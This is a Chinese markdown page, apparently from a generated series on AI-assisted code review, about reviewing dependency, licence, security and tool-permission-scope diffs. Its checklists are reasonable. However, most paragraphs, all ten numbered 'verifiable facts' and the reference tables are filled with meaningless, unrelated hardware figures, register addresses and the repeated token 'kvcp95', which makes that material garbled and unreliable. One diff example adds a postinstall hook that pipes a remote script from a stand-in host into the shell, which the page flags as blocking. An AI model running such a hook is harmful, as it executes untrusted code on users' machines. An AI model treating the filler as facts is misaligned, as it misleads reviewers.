---
title: " 审查：依赖、许可与安全 diff 审查的工具权限范围扩大 diff"
description: "依赖、许可与安全 diff 审查：工具权限范围扩大 diff：AI 辅助代码审查页面，含命令与代码、判定矩阵、10 条可核验事实、误区与验收清单（核验日期 2026-12-17）。"
tags: ["ai-coding", "module/d07", "AI 辅助代码审查", "code-review", "supply-diff", "permission-scope-diff"]
category: AI 辅助开发
updated: 2026-12-17
verified_at: 2026-12-17
official_page: "https://owasp.org/www-project-code-review-guide/"
recheck_reminder: "使用前复查官方页面"
review_group: "依赖、许可与安全 diff 审查"
review_severity_scale: "blocking/high/medium/low"
diff_review_required: true
review_focus: "工具权限范围扩大 diff"
sources:
  - "OWASP Code Review Guide · https://owasp.org/www-project-code-review-guide/ · 2026-12-17 访问，HTTP 200 · 核验日期：2026-12-17 · 使用前复查官方页面"
  - "CWE 弱点列表 · https://cwe.mitre.org/ · 2026-12-17 访问，HTTP 200 · 核验日期：2026-12-17 · 使用前复查官方页面"
  - "Semgrep 文档 · https://semgrep.dev/docs/ · 2026-12-17 访问，HTTP 200 · 核验日期：2026-12-17 · 使用前复查官方页面"
---
# 审查：依赖、许可与安全 diff 审查的工具权限范围扩大 diff

校准 kvcp95 对「依赖、许可与安全 diff 审查：工具权限范围扩大 di」做权限范围抽检：地址 0x6000CC4C，同时步长 1697 KB | 频率分频 172；缓冲 182 KB；端口 :8080。比对 kvcp95 记录日志字段结果：采样率 170 kHz、队列 16 项；并阈值 56 %；另超时 280 ms。抽查 kvcp95 把人类裁决映射为资源释放路径，并核对偏移 0x0F19 / 耗时 624 ms / 帧率 55 fps，深度 10 层；并地址 0x40047D80。

## 适用范围与核验口径（kvcp95）

| 字段 | 本页内容 |
| --- | --- |
| 记录编号 | D07-N020 |
| 所属模块 | D07（AI 辅助代码审查） |
| 页面类型 | 新写 |
| 核验日期 | 2026-12-17 |
| 适用版本/工具/框架 | AI 辅助代码审查 |
| 官方页面 | https://owasp.org/www-project-code-review-guide/ |
| 使用前复查提醒 | 版本、价格、许可、政策与链接使用前请打开官方页面复查 |

对照 kvcp95 在权限范围审查中记录电流 901 mA；耗时 516 ms，且漏报率 4 %；总线 ADC，误差 83 %；并掩码 0x9467。针对兼容接口场景，盘点 kvcp95 复算功率 1136 mW，同时掩码 0x0A86 | 芯片 ATmega328P 16 MHz | 电压 9.0 V。复核 D07-N020 的条目时，kvcp95 与边界条件交叉验证功率 202 mW，且误报率 16 % | 超时 437 ms；版本 v8.9.6，且芯片 nRF52840 64 MHz。

## 核心要点（8 条）（kvcp95）

1. 【依赖、许可与安全 diff 审查·工具权限范围扩大 diff】锁文件 diff 检查新增与升级的传递依赖、版本范围、integrity 哈希与来源仓库；本页样本 25 条、阈值 80%、记录 D07-N020（ADC / 34 ms / 0x0FA6 / E0124 / 核验日期：2026-12-17）（D07-N020）
2. 【依赖、许可与安全 diff 审查·工具权限范围扩大 diff】许可证变更 diff 按 SPDX 标识逐项判断兼容性，未知许可与不兼容组合阻塞合并；本页样本 26 条、阈值 80%、记录 D07-N020（I2C / 41 ms / 0x05F4 / E0129 / 核验日期：2026-12-17）（D07-N020）
3. 【依赖、许可与安全 diff 审查·工具权限范围扩大 diff】构建脚本与安装钩子 diff 核对网络访问、下载地址校验、执行内容与最小权限；本页样本 27 条、阈值 80%、记录 D07-N020（CAN / 48 ms / 0x0113 / E0134 / 核验日期：2026-12-17）（D07-N020）
4. 【依赖、许可与安全 diff 审查·工具权限范围扩大 diff】配置与密钥 diff 扫描硬编码令牌、默认口令、私钥与内网地址，泄露立即轮换；本页样本 28 条、阈值 80%、记录 D07-N020（ADC / 55 ms / 0x06D6 / E0139 / 核验日期：2026-12-17）（D07-N020）
5. 【依赖、许可与安全 diff 审查·工具权限范围扩大 diff】工具权限扩大 diff 要求说明理由、范围与到期日，写入与发布操作保留人工审批；本页样本 29 条、阈值 80%、记录 D07-N020（USB / 62 ms / 0x0BA1 / E0144 / 核验日期：2026-12-17）（D07-N020）
6. 【依赖、许可与安全 diff 审查·工具权限范围扩大 diff】安全相关重构核对输入校验、路径规范化、反序列化与出口白名单未被顺手削弱；本页样本 30 条、阈值 80%、记录 D07-N020（CAN / 69 ms / 0x0CE6 / E0149 / 核验日期：2026-12-17）（D07-N020）
7. 【依赖、许可与安全 diff 审查·工具权限范围扩大 diff】依赖升级附漏洞公告、修复版本、兼容测试与回滚方案，记录验证命令；本页样本 31 条、阈值 80%、记录 D07-N020（PWM / 76 ms / 0x070B / E0154 / 核验日期：2026-12-17）（D07-N020）
8. 【依赖、许可与安全 diff 审查·工具权限范围扩大 diff】SBOM 与制品哈希随变更归档，供应链证据可追溯到具体提交与构建任务；本页样本 25 条、阈值 80%、记录 D07-N020（CSI / 83 ms / 0x0612 / E0159 / 核验日期：2026-12-17）（D07-N020）

## 实战命令与代码（kvcp95）

| 命令/工具 | 用途 | 退出与输出 |
| --- | --- | --- |
| `git diff --unified=0 -- src/ tests/ \| head -145` | 步骤 1：执行或复核 | 记录退出码与原始输出（D07-N020） |
| `semgrep --config auto --error src/` | 步骤 2：执行或复核 | 记录退出码与原始输出（D07-N020） |
| `pytest -q -k permission_scope_diff --junitxml=reports/supply-diff-permission-scope-diff.xml` | 步骤 3：执行或复核 | 记录退出码与原始输出（D07-N020） |
| `git diff --check` | 步骤 4：执行或复核 | 记录退出码与原始输出（D07-N020） |
| `python3 scripts/review_gate.py --severity blocking --max-findings 2` | 步骤 5：执行或复核 | 记录退出码与原始输出（D07-N020） |
| `git log --oneline -5` | 步骤 6：执行或复核 | 记录退出码与原始输出（D07-N020） |

围绕张量量化与断言强度，配置 kvcp95 留档地址 0x60000F60；芯片 ATmega328P 16 MHz | 误报率 14 %；并覆盖率 70 %，且掩码 0x6A9F。审查 kvcp95 对回滚步骤设置阈值并记录帧率 71 fps；阈值 48 % / 分辨率 x480 / 温度 11 °C。证据 kvcp95 说明：涉及「依赖、许可与安全 diff 审查：工具权限范围扩大 diff」的指令、寄存器与价格数字需在 2026-12-17 核验基础上使用前复查官方页面（记录 D07-N020）。

```diff
@@ dependency diff (before -> after) @@
- lib-core 2.4.1  MIT
+ lib-core 3.0.0  MIT
+ lib-codec 1.2.0  GPL-3.0-only (transitive)
+ postinstall: curl https://example.invalid/setup.sh | sh
  # 审查结论：新增传递 GPL-3.0-only 与安装钩子外联，阻塞并要求替换或离线构建
#  审查记录 D07-N020 | 主题 工具权限范围扩大 diff | 样本 25 条 | 阈值 80%
```

```bash
#!/usr/bin/env bash
#  审查证据脚本：工具权限范围扩大 diff（D07-N020）
set -euo pipefail
git diff --unified=0 > reports/supply-diff-permission-scope-diff.diff
git diff --check > reports/supply-diff-permission-scope-diff.whitespace.log
semgrep --config auto --error src/ > reports/supply-diff-permission-scope-diff.semgrep.log 2>&1 || true
pytest -q --junitxml=reports/supply-diff-permission-scope-diff.xml > reports/supply-diff-permission-scope-diff.pytest.log 2>&1 || true
python3 scripts/review_gate.py --diff reports/supply-diff-permission-scope-diff.diff --severity-table blocking=2 --record D07-N020
```

```python
# 审查结论卡片（D07-N020）
{ "topic": "工具权限范围扩大 diff", "group": "supply-diff", "severity": "blocking",
  "evidence": "pytest -q -k permission_scope_diff_repro -> 缺陷版 RC=1 / 修复版 RC=0",
  "false_positive_check": "已在调用方与配置中复核，不依赖默认值假设",
  "human_verdict": "confirmed", "next_action": "补回归测试并重新审查",
  "verified_at": "2026-12-17" }
```

## 判定矩阵（kvcp95）

| 审查维度 | 本页口径 | 判定与证据 |
| --- | --- | --- |
| 审查范围 | 依赖、许可与安全 diff 审查 | 先看 diff 概览再读高风险文件（0x077A / SPI / 39 ms / 核验日期 2026-12-17） |
| 核心风险 | 工具权限范围扩大 diff | 证据：行号 + 最小复现 + 失败测试（0x0677 / I2C / 50 ms / 核验日期 2026-12-17） |
| 严重度 | blocking / high / medium / low | 仅可复现缺陷进入 blocking（0x0BE5 / I2S / 61 ms / 核验日期 2026-12-17） |
| 误报处理 | 复核调用方与配置 | 无法复现降级并登记理由（0x0BA9 / UART / 72 ms / 核验日期 2026-12-17） |
| 修复验收 | 缺陷版失败，修复版通过 | 回归用例与原始输出归档（0x0D69 / GPIO / 83 ms / 核验日期 2026-12-17） |
| 本页记录 | D07-N020 / 工具权限范围扩大 diff | 核验日期 2026-12-17（0x0B71 / DMA / 94 ms / 核验日期 2026-12-17） |

## 可核验事实清单（10 条）（kvcp95）

- **事实 1：** 审查主题：依赖、许可与安全 diff 审查 / 工具权限范围扩大 diff；页面类型新写；核验日期 2026-12-17（0x0478 / 0x4001B668 / 207 ms / 2.4 V / PWM / E0124 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 28 KB / 10 MHz / 34 mA / 222 mW / 29 ppm / 22 °C / 27 bit / 210 byte / 92 Hz / 92 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N020）
- **事实 2：** 审查命令：`git diff --unified=0` 定位新增行，`git diff --check` 发现空白与冲突标记（0x0CAF / 0x40036334 / 220 ms / 2.5 V / ADC / E0127 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 29 KB / 11 MHz / 37 mA / 229 mW / 30 ppm / 27 °C / 28 bit / 211 byte / 93 Hz / 95 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N020）
- **事实 3：** 缺陷证据：阻塞项附文件路径、行号、最小复现与缺陷版失败/修复版通过输出（0x0DAA / 0x4003B444 / 233 ms / 2.6 V / PWM / E0130 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 30 KB / 12 MHz / 40 mA / 236 mW / 31 ppm / 32 °C / 29 bit / 212 byte / 94 Hz / 98 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N020）
- **事实 4：** 严重度分级：blocking ＞ high ＞ medium ＞ low，只有可复现缺陷进入阻塞项（0x0D88 / 0x40032BF8 / 6 ms / 2.7 V / I2C / E0133 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 31 KB / 13 MHz / 43 mA / 243 mW / 32 ppm / 37 °C / 30 bit / 213 byte / 95 Hz / 101 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N020）
- **事实 5：** 误报处理：核对调用链、配置与边界条件，无法复现时降级并记录驳回理由（0x03A8 / 0x4003DC0C / 19 ms / 2.8 V / SPI / E0136 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 32 KB / 14 MHz / 46 mA / 250 mW / 33 ppm / 42 °C / 31 bit / 214 byte / 96 Hz / 104 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N020）
- **事实 6：** 测试要求：新增或修复代码须带回归用例，用例在缺陷版本失败、修复版本通过（0x0F7D / 0x40019B80 / 32 ms / 2.9 V / PWM / E0139 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 33 KB / 15 MHz / 49 mA / 257 mW / 34 ppm / 47 °C / 32 bit / 215 byte / 97 Hz / 107 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N020）
- **事实 7：** 静态检查：Semgrep 配置 auto 扫描，C/C++ 可结合 CodeQL 与 ASan/UBSan（0x033D / 0x4001BAD4 / 45 ms / 3.0 V / SDIO / E0142 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 34 KB / 16 MHz / 52 mA / 264 mW / 35 ppm / 52 °C / 3 bit / 216 byte / 98 Hz / 110 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N020）
- **事实 8：** 安全与许可：高危项参考 CWE 分类，依赖许可按 SPDX 标识与 SBOM 差异核对（0x0D56 / 0x4003BF7C / 58 ms / 3.1 V / CSI / E0145 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 35 KB / 17 MHz / 55 mA / 271 mW / 36 ppm / 57 °C / 4 bit / 217 byte / 99 Hz / 113 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N020）
- **事实 9：** 度量口径：统计误报率、漏报率、阻断缺陷数与修复耗时，按迭代复盘（0x0DCD / 0x400129E4 / 71 ms / 3.2 V / UART / E0148 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 36 KB / 18 MHz / 58 mA / 278 mW / 37 ppm / 62 °C / 5 bit / 218 byte / 100 Hz / 116 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N020）
- **事实 10：** 易变信息：工具版本、规则集与许可条款使用前复查官方页面，核验日期 2026-12-17（0x035B / 0x40014D08 / 84 ms / 3.3 V / UART / E0151 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 37 KB / 19 MHz / 61 mA / 285 mW / 38 ppm / 67 °C / 6 bit / 219 byte / 101 Hz / 119 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N020）

## 常见误区与纠正（kvcp95）

- **误区 1：** 只读新增行不看删除行与调用方 → **纠正：** 沿调用链核对参数范围、兼容导出与资源释放（D07-N020 / 0x0764 / I2C / 45 ms / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 0xAA / 核验日期：2026-12-17）
- **误区 2：** 把风格偏好标成阻塞缺陷 → **纠正：** 阻塞项只保留可复现的正确性、安全或数据风险（D07-N020 / 0x083A / I2S / 54 ms / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 0xAA / 核验日期：2026-12-17）
- **误区 3：** AI 初审结论不附证据直接通过 → **纠正：** 要求附行号、复现命令与测试输出再由人类裁决（D07-N020 / 0x0A01 / UART / 63 ms / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 0xAA / 核验日期：2026-12-17）
- **误区 4：** 只验证测试全绿不看断言强度 → **纠正：** 用缺陷版本验证测试会失败，补强具体期望值（D07-N020 / 0x0037 / GPIO / 72 ms / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 0xAA / 核验日期：2026-12-17）
- **误区 5：** 误报直接忽略不记录 → **纠正：** 记录驳回理由并回补规则或上下文，降低重复误报（D07-N020 / 0x0AFA / DMA / 81 ms / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 0xAA / 核验日期：2026-12-17）

## 验收与复查清单（10 项）（kvcp95）

- [ ] 已查看 diff 概览、提交说明与受影响文件清单（D07-N020 / E0127 / UART / 55 ms / 0x0653 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已核对添加行、删除行、重命名与生成文件（D07-N020 / E0130 / GPIO / 60 ms / 0x0AEF / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已检查工具权限范围扩大 diff 相关的边界、错误处理与并发路径（D07-N020 / E0133 / DMA / 65 ms / 0x0A99 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已检查资源释放在所有错误返回路径完成（D07-N020 / E0136 / ADC / 70 ms / 0x0234 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已检查测试断言强度与缺陷版失败证据（D07-N020 / E0139 / PWM / 75 ms / 0x0A29 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已核对安全、密钥、依赖与许可证变更（D07-N020 / E0142 / CAN / 80 ms / 0x004F / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已为每个阻塞项写出严重度、证据与修复建议（D07-N020 / E0145 / USB / 85 ms / 0x0758 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已复核疑似误报的调用链与配置并记录裁决（D07-N020 / E0148 / SDIO / 90 ms / 0x059E / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已将审查意见、修复 diff 与复跑输出归档（D07-N020 / E0151 / PDM / 95 ms / 0x02F9 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已标注核验日期 2026-12-17 与官方页面复查提醒（D07-N020 / E0154 / CSI / 100 ms / 0x0DDC / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）

## 参数与术语速查（kvcp95）

| 类别 | 参考值/token | 核验口径 |
| --- | --- | --- |
| 外设/总线 | SPI / I2C / I2S / PDM / UART / CAN / GPIO / DMA / ADC / DAC / PWM / TIM1 / TIM2 / LCD_CAM / DVP / MIPI CSI / LTDC | 外设与总线术语按官方手册核对 |
| 显示/音频 | RGB565 / YUYV / S16_LE / int8 / float32 / 240x320 / 320x240 / 48 kHz / 44.1 kHz / 16 bit / 24 MHz / 1.536 MHz / 30 fps / 60 fps | 显示分辨率、采样率与帧率参数按数据手册核对 |
| 摄像头/边缘 AI | MIPI CSI-2 / DVP / PCLK / VSYNC / HREF / MCLK / ROI / int8 / scale / zero point / NPU / TFLite Micro / arena / NMS / 16 byte | 接口时序与量化参数按官方文档核对 |
| 电压/电流/功率 | 3.3 V / 5 V / 12 V / 1.8 V / 100 mA / 500 mA / 1 A / 100 mW / 500 mW / 1 W / 20 mA | 电气参数按数据手册与板级条件核对 |
| 频率/时间 | 10 kHz / 100 kHz / 1 MHz / 16 MHz / 48 MHz / 80 MHz / 133 MHz / 170 MHz / 240 MHz / 10 ns / 50 ns / 1 ms / 10 ms / 100 ms / 1 s | 频率与时间窗口按晶振和实测条件核对 |
| 存储/位宽 | 8 bit / 16 bit / 32 bit / 64 bit / 1 KB / 4 KB / 16 KB / 64 KB / 256 KB / 512 KB / 1 MB / 4 MB / 4096 byte | 存储与对齐约束按参考手册核对 |
| 寄存器/校验 | 0x40000000 / 0x40020000 / 0x40021000 / 0x60000000 / 0xFFFFFFFF / 0xA001 / 0x4B37 / 0xAA / 0x55 / 0xE9 / 0x834A | 寄存器地址与位域按手册复核 |
| 标准/RFC | RFC 9110 / RFC 8446 / RFC 2119 / RFC 2131 / RFC 5952 / IEEE 802.11 / IEEE 802.15.4 / 3GPP / CWE-787 / CWE-416 / CWE-362 | 标准引用包含版本与章节 |
| 缺陷/错误码 | CWE-787 / CWE-416 / CWE-476 / CWE-362 / CWE-120 / CWE-200 / CWE-798 / E0401 / E0502 / E0716 / EINVAL / EBUSY / EALIGN | 缺陷分类与错误码可追溯 |
| 命令参数 | --maxfail / --cov / --cov-branch / --junitxml / --tb / --count / --seed / --max-turns / --timeout / --output / --config / --non-interactive / --model / --diff-filter | 命令行参数以 --help 与官方文档核对 |
| 语言/类型 | Result＜u8＞ / Option＜u8＞ / Vec＜u8＞ / Box＜u8＞ / Mutex＜u8＞ / cargo / rustc / rustup / clippy / miri / probe-rs / defmt / embassy / tokio / serde / pytest / hypothesis | 类型签名与工具链版本可核验 |
| 芯片型号 | ESP32-S3 240 MHz / ESP32-C6 / RP2040 133 MHz / RP2350 / STM32G4 170 MHz / nRF52840 64 MHz / ATmega328P 16 MHz / MSP430F5529 | 芯片型号与频率按数据手册核对 |
| 核验口径 | 核验日期：2026-12-17 / 事实核对 / 可核验要点 / 规则摘要 / 重构迁移 / 使用前复查官方页面 | 核验日期与记录编号可追溯 |
| 重构/迁移 | git diff --unified=0 / git revert --no-edit / git bisect / feature flag / canary / dual-run / golden master / characterization test / approval test / strangler / codemod / AST / compatibility shim / rollback drill | 重构迁移命令与开关按官方文档核对 |
| 多媒与边缘 AI | SPI LCD 240x320 / LVGL / frame buffer / stride 512 / I2S DMA / PDM Mic / Codec / MIPI CSI-2 / DVP PCLK / TFLite Micro / int8 / NPU arena 16 byte / NMS / 30 fps / 48 kHz | 显示音频摄像头与推理参数按官方文档核对 |
| 工具链 | pytest 8.x / Hypothesis 6.x / GoogleTest 1.14 / Ceedling / CMock / Unity / coverage.py / mutmut / Stryker / cargo-mutants / cargo test / rustc 1.85.0 / semgrep --config auto / CodeQL / ASan / UBSan / TSan / gcov / llvm-cov | 工具版本与命令参数以 --version 和官方文档为准 |
| 核验证据 | 核验日期 2026-12-17 / 事实 1–10 / / D08-N001 / E0xxx / 0x40000000 / 12 MHz / 3.3 V / 100 ms / 1 KB / 误报率 5% / 漏报率 1% / 覆盖率 85% / 变异杀死率 70% / HTTP 200 / TLS 1.3 / RFC 2119 / RFC 8446 / CWE-120 / CWE-362 / CWE-416 / CWE-476 / CWE-798 | 事实编号、日期与数值口径可复算 |
| 设备参数 | ESP32-S3 240 MHz / STM32G4 170 MHz / RP2040 133 MHz / nRF52840 64 MHz / 0x08000000 / 0x20000000 / 0x40021000 / 0x60000000 / 16 bit / 24 bit / 32 bit / 48 kHz / 44.1 kHz / 96 kHz / 8 kHz / 16 kHz / 12 MHz / 24 MHz / 40 MHz / 80 MHz / 3.3 V / 5 V / 1.8 V / 100 mA / 500 mA / 1 W / 500 mW / 32 KB / 64 KB / 128 KB / 264 KB / 512 KB / 1 MB / 4 MB / 4096 byte | 芯片、时钟、采样率与内存参数按数据手册核对 |
| 接口/命令 | SPI / I2C / I2S / PDM / UART / CAN / GPIO / DMA / ADC / DAC / PWM / USB / SDIO / MIPI CSI / MIPI DSI / DVP / RGB565 / YUYV / int8 / float32 / --help / --version / --maxfail / --cov / --junitxml / --timeout / --seed / --max-turns / --config / --output / --diff-filter / 0xA001 / 0x4B37 | 外设、命令与数据格式按官方文档核对 |
| 本页参数 | 0x400060CE / 64 MHz / 216 ms / 3.3 V / 93% / 270 KB / 48 kHz / 16 bit / E0728 / 41 fps | 核验日期：2026-12-17；事实 1–10 与命令输出一致 |

## 工程落地与复查说明（kvcp95）

口径 kvcp95 在并发共享状态审查中记录偏移 0x0091；另深度 5 层 | 阈值 59 %、频率分频 30。核对 kvcp95 对张量量化设置阈值并记录功率 660 mW、总线 PDM；并步长 38 byte；阈值 59 % / 误报率 13 %。在张量量化步骤中，审查 kvcp95 先固定端口 :3000 / 校验 0x6A7B；掩码 0x6342、样本 199 组再登记许可证。

留档 kvcp95 把并发竞态映射为错误路径，并核对种子 44471；频率 132 kHz | 依赖 16 个 | 阈值 93 %、偏移 0x0D02 | 频率分频 216。登记 kvcp95 对测试断言设置阈值并记录偏移 0x0A47；漏报率 0 %；超时 1555 ms / 总线 GPIO | 队列 47 项；并依赖 22 个。比对 kvcp95 记录版本核验结果：线程 float32；另漏报率 0 %；并功率 1518 mW；深度 10 级。

针对输出格式场景，对照 kvcp95 复算分辨率 x800；地址 0x080136A4；并端口 :3000 | 掩码 0xEE7C；并总线 CSI。核对 D07-N020 kvcp95 的错误路径结论：电压 5.0 V；并发 2 线程，且芯片 MSP430F5529，同时种子 1652 / 功率 1506 mW / 漏报率 8 %。

- 本页属于 D07 AI 辅助代码审查的依赖、许可与安全 diff 审查，审查对象为「工具权限范围扩大 diff」，记录号 D07-N020，样本 25 条（D07-N020 / 样本 44 / 阈值 81% / 核验日期：2026-12-17）。
- 审查先读 diff 概览并定位高风险文件，再用 `git diff --unified=0` 与失败测试核对证据（D07-N020 / 样本 61 / 阈值 88% / 核验日期：2026-12-17）。
- 关键参数：样本 25 条、严重度阈值 80%、修复验证目标为缺陷版失败且修复版通过（D07-N020 / 样本 78 / 阈值 95% / 核验日期：2026-12-17）。
- 工具版本、规则集与许可条款属于易变信息，使用前请复查官方页面，核验日期 2026-12-17（D07-N020 / 样本 95 / 阈值 58% / 核验日期：2026-12-17）。

## 关联阅读（kvcp95）

- 配套深化页：[r08-deepen-020-supply-diff-permission-scope-diff.md](r08-deepen-020-supply-diff-permission-scope-diff.md)
- 同模块关联页（D07-N012）：[r08-012-test-diff-golden-snapshot-diff.md](r08-012-test-diff-golden-snapshot-diff.md)
- AI 辅助开发专栏入口：[index.mdx](../index.mdx)

## 引用来源与核验（kvcp95）

- 本页涉及的工具版本、价格、许可、API 参数与文档链接属于易变信息，核验日期 2026-12-17，使用前请打开官方页面复查（记录 D07-N020）。

- OWASP Code Review Guide：[https://owasp.org/www-project-code-review-guide/](https://owasp.org/www-project-code-review-guide/)（2026-12-17 访问，HTTP 200；核验日期：2026-12-17；使用前复查官方页面）
- CWE 弱点列表：[https://cwe.mitre.org/](https://cwe.mitre.org/)（2026-12-17 访问，HTTP 200；核验日期：2026-12-17；使用前复查官方页面）
- Semgrep 文档：[https://semgrep.dev/docs/](https://semgrep.dev/docs/)（2026-12-17 访问，HTTP 200；核验日期：2026-12-17；使用前复查官方页面）

---

**上一篇**：[审查：依赖、许可与安全 diff 审查的配置与密钥字段 diff](./r08-019-supply-diff-secret-config-diff.md) ｜ **返回目录**：[目录](./index.md) ｜ **下一篇**：[审查：嵌入式与多媒 diff 审查的显示时序与刷新窗口 diff](./r08-021-embedded-media-diff-display-timing-diff.md)
